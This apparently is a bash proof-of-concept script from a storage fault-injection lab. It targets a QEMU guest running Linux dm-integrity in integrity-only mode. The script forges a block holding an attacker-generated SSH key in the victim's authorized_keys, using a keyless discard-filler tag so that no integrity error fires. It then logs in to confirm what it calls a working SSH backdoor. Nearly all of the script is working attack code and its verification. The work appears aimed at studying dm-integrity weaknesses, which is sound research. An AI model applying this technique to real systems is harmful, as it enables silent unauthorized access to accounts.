#!/usr/bin/env bash
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/../../common/fault-inject/lib.sh"
EXP_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
EXP_NAME="$(basename "$EXP_DIR")"

VICTIM=victim
AKDIR="$REPO_ROOT/build/vm/h-authkey"
AKEY="$AKDIR/attacker_key"
SSH_PORT="${QEMU_SSH_PORT:-2222}"

victim_login() {
    ssh -i "$AKEY" -p "$SSH_PORT" \
        -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
        -o BatchMode=yes -o ConnectTimeout=6 -o IdentitiesOnly=yes \
        -o PreferredAuthentications=publickey \
        "${VICTIM}@localhost" "$@" </dev/null
}

victim_can_login() { set +e; victim_login 'echo IN' >/dev/null 2>&1; local r=$?; set -e; return $r; }

phase "H — integrity-only: forge an authorized_keys entry (controlled write)"
fi_require_guest
note "staging integrity-only setup + helpers → guest:$G_FI"
gssh "mkdir -p '$G_FI'"
gscp "$FI_DIR/teardown.sh" "$FI_DIR/find-lba.sh" "$EXP_DIR/setup-int.sh" "guest:$G_FI/"
note "guest: bringing up the dm-integrity-ONLY stack + victim sshd"
gssh "bash '$G_FI/setup-int.sh' full" | sed 's/^/    /'
fi_fetch_calib

mkdir -p "$AKDIR"
[[ -f "$AKEY" ]] || ssh-keygen -t ed25519 -f "$AKEY" -N '' -C 'attacker@cmp' >/dev/null
note "attacker pubkey: $(cat "$AKEY.pub")"

gssh "bash '$G_FI/setup-int.sh' reset" >/dev/null
read -r AK_BLOCK AK_OFF < <(g_find_lba "$G_MNT/authorized_keys" 0)
note "authorized_keys backs dm-integrity block $AK_BLOCK (offset $AK_OFF)"

phase "0. BASELINE — victim login with the attacker key (expect DENIED)"
if victim_can_login; then
    warn "victim login SUCCEEDED before the attack — stale authorized_keys?"
else
    note "DENIED as expected: the attacker's key is not in authorized_keys."
fi

phase "1. DETECTION — corrupt the authorized_keys block, leave the tag STALE"
fi_close
note "host: scribble over the block WITHOUT the key (stale tag → EIO on read)"
host_corrupt_only "$AK_BLOCK" "$AK_OFF" deadbeefdeadbeefdeadbeefdeadbeef
gssh "bash '$G_FI/setup-int.sh' full" >/dev/null
READ=$(gssh "cat $G_MNT/authorized_keys >/dev/null 2>&1 && echo READ_OK || echo READ_EIO")
note "guest read of authorized_keys: $READ"
gssh "dmesg | grep -i 'checksum failed' | tail -1" | sed 's/^/    /' || true
if victim_can_login; then
    warn "login unexpectedly succeeded under a stale tag"
else
    note "DETECTION PASS: stale tag → dm-integrity EIO → sshd can't read the file → login denied (loud)."
fi

phase "2. BYPASS — write the attacker's key + stamp DISCARD_FILLER (I3, NO key)"
fi_close
HEX=$(python3 -c "print((open('$AKEY.pub').read().strip()+'\n').encode().hex())")
COUNT=$(( ${#HEX} / 2 ))
note "host: overwrite the block prefix with the attacker key line, tag = 0xf6*32 (keyless — I3 discard-filler, --allow-discards)"
host_discard "$AK_BLOCK" "$AK_OFF" "$COUNT" --patch-hex "$HEX"
gssh "bash '$G_FI/setup-int.sh' full" >/dev/null
note "guest: authorized_keys now reads back the attacker's exact key (no EIO):"
gssh "head -2 $G_MNT/authorized_keys" | sed 's/^/    /'

phase "RESULT"
set +e
OUT=$(victim_login 'echo HIJACK_OK user=$(id -un) host=$(hostname) uid=$(id -u)' 2>/dev/null); rc=$?
set -e
if [[ $rc -eq 0 ]]; then
    note "PASS: $OUT"
    note "  • integrity-only ⇒ the attacker wrote an EXACT chosen SSH key (a CONTROLLED"
    note "    write — impossible on the dm-crypt-over-integrity labs, which decrypt to garbage);"
    note "  • the DISCARD_FILLER tag (I3, NO integrity key at all) kept dm-integrity silent (no EIO);"
    note "  • result: a working SSH backdoor into '$VICTIM' with no integrity alarm, fully keyless."
    note "  attacker key: $AKEY    (login: ssh -i $AKEY -p $SSH_PORT $VICTIM@localhost)"
else
    die "BYPASS login failed — inspect $G_MNT/authorized_keys and the guest dmesg"
fi
warn "scratch is now a plaintext integrity-only ext4; to run another case, reset it: ../../common/run.sh reset"
